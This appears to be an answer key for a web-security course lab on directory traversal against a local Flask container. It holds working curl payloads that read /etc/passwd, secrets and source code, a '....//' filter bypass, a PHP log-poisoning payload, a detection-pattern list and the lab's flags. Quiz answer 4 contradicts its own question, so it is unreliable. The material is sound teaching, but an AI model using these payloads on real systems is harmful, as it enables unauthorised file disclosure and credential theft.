# Answers: Directory Traversal

Course: WEB-200 (Web Attacks with Kali Linux) · Module 07 · Level 200 (OSWA)

Full worked solutions for `lab/README.md`, against the Acme Document Portal on
`http://127.0.0.1:8080` — a local container you own. Exact output can vary slightly by base-image
build; verify against *your* responses, which is the skill. A self-check quiz is at the end.

> Reminder: every command here targets only the lab container on `127.0.0.1`.

Bring the lab up first:

```bash
cd lab/ && docker compose up -d --build
```

---

## Exercise 1 — Discovery (TASK A)

**Methodology.** Load the home page and read the links:

```bash
curl -s http://127.0.0.1:8080/
```

Every list item links to two endpoints with a filename-shaped value:

```
/view?doc=welcome.txt        (view)
/download?file=welcome.txt   (download)
```

Two candidate sinks: parameter **`doc`** on `/view`, and parameter **`file`** on `/download`. Prove
each returns file *content*, not just the name:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=welcome.txt'        # prints the document body
curl -s 'http://127.0.0.1:8080/download?file=price-list.txt' # prints the price list body
```

Both return the *contents* of the named file — the classic directory-traversal sink. (If you prefer
to fuzz for the parameter name rather than read it from the HTML:
`ffuf -u 'http://127.0.0.1:8080/view?FUZZ=welcome.txt' -w params.txt -mc 200 -fs 0`.)

**Success:** two pairs — `/view` + `doc`, `/download` + `file` — both of which return file content.

---

## Exercise 2 — Confirm the primitive

This is a Linux container, so probe `/etc/passwd`. Try the relative traversal first:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=../../etc/passwd' | head -3
```

```
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
```

The document root is `/app/documents`, so two `../` reach `/`; but you don't have to count — overshoot
freely (`../../../../../../etc/passwd` also works, because `/` has no parent). Now the **absolute
path**, which needs *no* `../` at all because `os.path.join("/app/documents", "/etc/passwd")`
discards the base:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=/etc/passwd' | head -1
# root:x:0:0:root:/root:/bin/sh
```

**Decision point:** always try the bare absolute path — it's the fastest confirmation and many
developers never consider it. **Success:** a body starting `root:x:0:0:`.

---

## Exercise 3 — Read a secret outside the web root (FLAG 1)

The secret is at `/opt/portal-secrets/vault.txt` (never linked). Use the absolute path, or climb out
relatively:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=/opt/portal-secrets/vault.txt'
# DT-LAB{secret_0uts1de_w3br00t}

# relative equivalent (/app/documents -> ../../ -> /):
curl -s 'http://127.0.0.1:8080/view?doc=../../opt/portal-secrets/vault.txt'
# DT-LAB{secret_0uts1de_w3br00t}
```

**FLAG 1 = `DT-LAB{secret_0uts1de_w3br00t}`.** This is the finding: you read a file the application
deliberately kept out of its document library.

---

## Exercise 4 — Bypass the naive filter (FLAG 2)

First see the filter bite. `/download` runs `raw.replace("../","").replace("..\\","")`:

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:8080/download?file=../../../etc/passwd'
# 404  -> the ../ were stripped, leaving "etc/passwd", which doesn't exist under the doc root
```

**Reasoning.** The strip runs **once and non-recursively**. Give it `....//`: it finds the `../`
*inside* the sequence, deletes it, and the characters left on either side re-form a `../`:

```
....//               -> strip inner ../ ->  ../
....//config.ini     ->                     ../config.ini   (one level up = /app/config.ini)
```

`config.ini` lives in `/app` (one level above `/app/documents`), so one `....//` is enough:

```bash
curl -s 'http://127.0.0.1:8080/download?file=....//config.ini'
```

```
[database]
host = 127.0.0.1
...
[paths]
secret_vault   = /opt/portal-secrets/vault.txt
backup_keystore = /var/backups/portal/keystore.txt
[lab]
flag = DT-LAB{c0nf1g_f1le_read}
```

To reach `/etc/passwd` through the same filtered endpoint, stack the sequence:
`....//....//....//etc/passwd` → `../../../etc/passwd`.

**FLAG 2 = `DT-LAB{c0nf1g_f1le_read}`.** Keep the whole `config.ini` body — the `backup_keystore`
line is the Exercise 6 clue. (Note the leaked DB credentials too; in a real engagement those feed
lateral movement.)

**Dead ends worth knowing:** single URL-encoding (`%2e%2e%2f`) does *not* help here, because Flask
decodes the query string *before* the handler runs, so the filter sees already-decoded `../` and
strips it — the `....//` trick, which survives the strip itself, is the right tool. (Double-encoding
would matter only if a second decode happened after the filter, which it doesn't in this app.)

---

## Exercise 5 — Disclose the application source (FLAG 3)

Use the *unfiltered* `/view` endpoint. The app runs from `/app`, so its source is `/app/app.py` —
one level above the doc root:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=../app.py'
# ... you see the full Flask source, including:
# BUILD_TOKEN = "DT-LAB{s0urce_c0de_disclosed}"
```

Absolute path and double-URL-encoding both work too (the latter useful to slip past an upstream
device in a real target):

```bash
curl -s 'http://127.0.0.1:8080/view?doc=/app/app.py' | grep BUILD_TOKEN
curl -s 'http://127.0.0.1:8080/view?doc=%252e%252e%252fapp.py'   # only if a 2nd decode occurs upstream
```

Reading the source confirms *why* Exercise 4 worked (you can now see the `.replace("../","")` line)
and reveals both routes — black-box turned white-box.

**FLAG 3 = `DT-LAB{s0urce_c0de_disclosed}`.**

---

## Exercise 6 — Chain the config leak into a second secret (FLAG 4)

From Exercise 4's `config.ini`, the `[paths]` section pointed at a file you could never have
guessed:

```
backup_keystore = /var/backups/portal/keystore.txt
```

Read it with the view endpoint:

```bash
curl -s 'http://127.0.0.1:8080/view?doc=/var/backups/portal/keystore.txt'
# DT-LAB{ch41ned_t0_k3yst0re}
```

(Through the filtered `/download` endpoint it would be
`....//....//var/backups/portal/keystore.txt` → `../../var/backups/portal/keystore.txt`.)

**FLAG 4 = `DT-LAB{ch41ned_t0_k3yst0re}`.** This is the engagement loop in miniature: read a file →
it names the next file → read that. One disclosure primitive, applied repeatedly, walks the whole
filesystem the process can see.

**Clue line:** `backup_keystore = /var/backups/portal/keystore.txt` in `config.ini`.

---

## Teardown

```bash
cd lab/ && docker compose down && docker image rm dt-lab-portal:1.0
```

---

## Self-check quiz

1. In one sentence each, distinguish **directory traversal**, **LFI**, and **RFI** by their *sink*.
2. Why does a bare absolute path like `?doc=/etc/passwd` often work even when the code does
   `os.path.join(base, user_input)`?
3. The portal's `/download` filter is `raw.replace("../","")`. Show, character by character, why
   `....//` survives it, and why making the replace **recursive** (loop until no `../` remains)
   would still not be a correct fix.
4. You send `?doc=../../etc/passwd` and get a 404, but `?doc=../../../../../../etc/passwd` returns
   the file. Explain both results.
5. When does **single** URL-encoding (`%2e%2e%2f`) help bypass a filter, and when does it do
   nothing? When do you need **double** URL-encoding (`%252e%252e%252f`)?
6. Why is the historical **null-byte** trick (`/etc/passwd%00.pdf`) irrelevant against this Flask
   app, and what endpoint pattern makes it relevant on legacy stacks?
7. You read a `.php` file through a traversal and the browser shows you its *source code*. Did you
   get code execution? Explain, and name one thing that would change the answer.
8. Describe the full LFI-to-RCE **log-poisoning** chain conceptually. Which single property of the
   vulnerable sink decides whether this is even possible?
9. Give the two strongest fixes for a file-download feature, in priority order, and say why input
   *blocklisting* (stripping `../`) is not one of them.
10. List four request substrings a WAF or log monitor should alert on for traversal, including one
    encoded and one nested form.

### Answers

1. **Traversal** — the path is used to **read/write** a file → disclosure. **LFI** — the path is
   **included/executed** as local code → usually RCE. **RFI** — the path is a **remote URL** that is
   included/executed → direct RCE. Same path-control root cause, different sink.
2. Because joining an absolute path onto a base **discards the base** in many languages/APIs
   (`os.path.join("/app/documents","/etc/passwd") == "/etc/passwd"`; Java `new File(base,abs)`, naive
   string concat, etc.). The absolute input simply *is* the final path.
3. `....//` = `. . . . / /`. The replace scans left-to-right, finds `../` at the middle
   (`.`,`.`,`/`), deletes it, and the leftover `.`,`.` + trailing `/` re-join as `../` — one pass
   turns `....//` into `../`. Making it **recursive** removes all literal `../`, but it still
   operates on the *string*, not the resolved path: absolute paths (`/etc/passwd`), other encodings,
   and `..\` on Windows all bypass it. String rewriting is the wrong layer — canonicalise and verify
   containment instead.
4. Doc root is `/app/documents`, so you need two `../` to reach `/`, then `etc/passwd`. Wait —
   `../../etc/passwd` *does* resolve to `/etc/passwd` and works; a 404 there would mean you miscounted
   or the bytes were altered. The key teaching point: **overshooting is safe** — `/` has no parent,
   so the extra `../` in `../../../../../../etc/passwd` are ignored and it reliably works from any
   depth. (Practical rule: don't count, overshoot.)
5. Single URL-encoding helps when a filter/router/proxy inspects the **raw** string but the
   component that builds the path **decodes once first** — the encoded `../` slips past the literal
   match, then is decoded into `../`. It does **nothing** when the filter sees the value *after* the
   framework already decoded it (our Flask case). **Double** encoding is needed when there are **two
   decode stages** (e.g. front proxy decodes once, back-end app decodes again): `%252e…` → `%2e…`
   (past the filter) → `../` (at the sink).
6. Flask/Python use length-counted strings, and the app appends no fixed extension, so there's no
   C-string truncation to exploit and nothing to cut. It's relevant on **legacy C-backed stacks
   (old PHP < 5.3.4)** where the code did `open(base + name + ".ext")` — `name%00` truncated at the
   NUL, dropping the forced extension.
7. **No** — you read the file as *bytes/text* (disclosure), the engine never executed it. It would
   become code execution only if the sink **includes/executes** the path (PHP `include`, a template
   engine, a classloader) instead of `open()`-ing it — i.e. if it were LFI, not traversal.
8. Inject code into something the server **writes to a log** (e.g. a `User-Agent:
   <?php system($_GET['c']); ?>`), producing a poisoned line in `access.log`. Then point the
   **including** sink at that log (`?page=/var/log/apache2/access.log`); when the engine `include`s
   the log, it parses and **executes** your injected PHP. The deciding property: the vulnerable sink
   must **include/execute** the file, not merely read it. (A pure-read traversal cannot be poisoned
   into RCE this way.)
9. (1) **Indirect object reference / allowlist by ID** — map an opaque id to a known server-side
   path so the user never supplies a path at all. (2) **Canonicalise the resolved path
   (`realpath`) then verify it still starts with the intended base** before opening. Blocklisting
   `../` fails because it's the wrong layer: it misses absolute paths, encodings, `..\`, nested
   `....//`, and symlinks — string edits can't express "stay inside this directory".
10. Any of: `../`, `..\`, `....//`, `%2e%2e%2f` (encoded), `%252e%252e%252f` (double-encoded),
    `..%2f` / `..%5c`, overlong `%c0%ae`/`%c0%af`, and requests naming sensitive files
    (`/etc/passwd`, `win.ini`, `web.config`, `id_rsa`, `.env`, `/proc/self/`). A good answer includes
    at least one encoded and one nested (`....//`) form.
